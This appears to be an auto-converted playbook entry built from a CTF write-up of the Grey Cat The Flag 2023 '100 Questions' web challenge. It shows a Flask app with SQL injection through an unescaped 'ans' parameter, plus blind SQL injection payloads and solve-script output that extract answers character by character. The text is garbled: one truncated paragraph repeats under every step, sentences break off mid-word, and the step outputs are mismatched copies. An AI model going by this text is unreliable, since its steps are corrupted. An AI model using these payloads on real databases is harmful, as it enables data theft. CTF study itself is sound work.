---
id: challenge-100-questions-04166a
name: 100 Questions
description: 137 solves / 50 points Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆
category: web
triggers: [100 questions, sql_injection, grey cat the flag 2023 qualifiers, questions]
tools: [python, file]
artifacts: [.zip, .db, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-016dd681b5e3
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# 100 Questions

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-016dd681b5e3.json` (`TECH-0F021CC6105CBB85`)
**Source validation:** `imported`

## When to use

- 100 Questions
- sql_injection
- Grey Cat The Flag 2023 Qualifiers

## Steps

### 1. Enumeration

Home page: In here, we can type an answer based on the question's equation. In this challenge, we can download a file: In app.py, we can see the web application's main logic: In route /, it'll check the qn_id GET parameter's value is digit or not, and is between 1 to 100. So... No Server-Side Template Injection (SSTI) :( Next, it'll fetch the question based on the qn_id GET parameter's value: As you can see, it doesn't have any prepared statement. But, since qn_id is validated, we can't do SQL i

```bash
┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/100-Questions)-[2023.05.20|11:58:13(HKT)]
└> file dist.zip
dist.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/100-Questions)-[2023.05.20|11:58:15(HKT)]
└> unzip dist.zip
Archive:  dist.zip
  inflating: app.py
  inflating: database.db
 extracting: requirements.txt
  inflating: templates/index.html
```

### 2. Enumeration (command 2)

Home page: In here, we can type an answer based on the question's equation. In this challenge, we can download a file: In app.py, we can see the web application's main logic: In route /, it'll check the qn_id GET parameter's value is digit or not, and is between 1 to 100. So... No Server-Side Template Injection (SSTI) :( Next, it'll fetch the question based on the qn_id GET parameter's value: As you can see, it doesn't have any prepared statement. But, since qn_id is validated, we can't do SQL i

```python
from flask import Flask, render_template, request
import sqlite3

app = Flask(__name__)

@app.route("/", methods=["GET"])
def index():
    qn_id, ans= request.args.get("qn_id", default="1"), request.args.get("ans", default="")

    # id check, i don't want anyone to pollute the inputs >:(
    if not (qn_id and qn_id.isdigit() and int(qn_id) >= 1 and int(qn_id) <= 100):
        # invalid!!!!!
        qn_id = 1
    
    # get question
    db = sqlite3.connect("database.db")
    cursor = db.execute(f"SELECT Question FROM QNA WHERE ID = {qn_id}")
    qn = cursor.fetchone()[0]

    # check answer
    cursor = db.execute(f"SELECT * FROM QNA WHERE ID = {qn_id} AND Answer = '{ans}'")
    result = cursor.fetchall()
    correct = True if result != [] else False

    return render_template("index.html", qn_id=qn_id, qn=qn, ans=ans, correct=correct)

if __name__ == "__main__":
    app.run()
```

### 3. Enumeration (command 3)

Home page: In here, we can type an answer based on the question's equation. In this challenge, we can download a file: In app.py, we can see the web application's main logic: In route /, it'll check the qn_id GET parameter's value is digit or not, and is between 1 to 100. So... No Server-Side Template Injection (SSTI) :( Next, it'll fetch the question based on the qn_id GET parameter's value: As you can see, it doesn't have any prepared statement. But, since qn_id is validated, we can't do SQL i

```python
# get question
    db = sqlite3.connect("database.db")
    cursor = db.execute(f"SELECT Question FROM QNA WHERE ID = {qn_id}")
    qn = cursor.fetchone()[0]
```

### 4. Exploitation

That being said, we need to exfiltrate data from the database via SQL injection. Since there's no data is returned after the SQL query, Union-based SQL injection doesn't work in here. We try that: Found 3 columns in table QNA: Note: ORDER BY 4 will trigger "500 INTERNAL SERVER ERROR", which means there are 3 columns. No data is returned: Hence, this is a Blind-based SQL injection. More specifically, it's blind SQL injection with conditional responses: That being said, we should be able to exfilt Documented artifact: ' ORDER BY 3-- -

**Expected:** ┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/100-Questions)-[2023.05.20|13:32:57(HKT)] └> python3 solve.py [...] [+] Found answer: g in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 1, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = 'g'-- - [+] Found answer: gr in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 2, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = 'r'-- - [+] Found answer: gre in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 3, 1) FROM QNA WHERE ID=

### 5. Exploitation (command 2)

That being said, we need to exfiltrate data from the database via SQL injection. Since there's no data is returned after the SQL query, Union-based SQL injection doesn't work in here. We try that: Found 3 columns in table QNA: Note: ORDER BY 4 will trigger "500 INTERNAL SERVER ERROR", which means there are 3 columns. No data is returned: Hence, this is a Blind-based SQL injection. More specifically, it's blind SQL injection with conditional responses: That being said, we should be able to exfilt Documented artifact: ' UNION SELECT 'string1','string2','string3'-- -

**Expected:** ┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/100-Questions)-[2023.05.20|13:32:57(HKT)] └> python3 solve.py [...] [+] Found answer: g in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 1, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = 'g'-- - [+] Found answer: gr in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 2, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = 'r'-- - [+] Found answer: gre in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 3, 1) FROM QNA WHERE ID=

### 6. Exploitation (command 3)

That being said, we need to exfiltrate data from the database via SQL injection. Since there's no data is returned after the SQL query, Union-based SQL injection doesn't work in here. We try that: Found 3 columns in table QNA: Note: ORDER BY 4 will trigger "500 INTERNAL SERVER ERROR", which means there are 3 columns. No data is returned: Hence, this is a Blind-based SQL injection. More specifically, it's blind SQL injection with conditional responses: That being said, we should be able to exfilt Documented artifact: ' OR 1=1-- - ' OR 1=2-- -

**Expected:** ┌[siunam♥earth]-(~/ctf/Grey-Cat-The-Flag-2023-Qualifiers/Web/100-Questions)-[2023.05.20|13:32:57(HKT)] └> python3 solve.py [...] [+] Found answer: g in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 1, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = 'g'-- - [+] Found answer: gr in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 2, 1) FROM QNA WHERE ID=42 LIMIT 1 OFFSET 0) = 'r'-- - [+] Found answer: gre in question ID 42, payload: 2' AND (SELECT SUBSTR(Answer, 3, 1) FROM QNA WHERE ID=

## Placeholders to review

`HKT`, `GET`, `SELECT`, `FROM`, `QNA`, `WHERE`, `AND`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
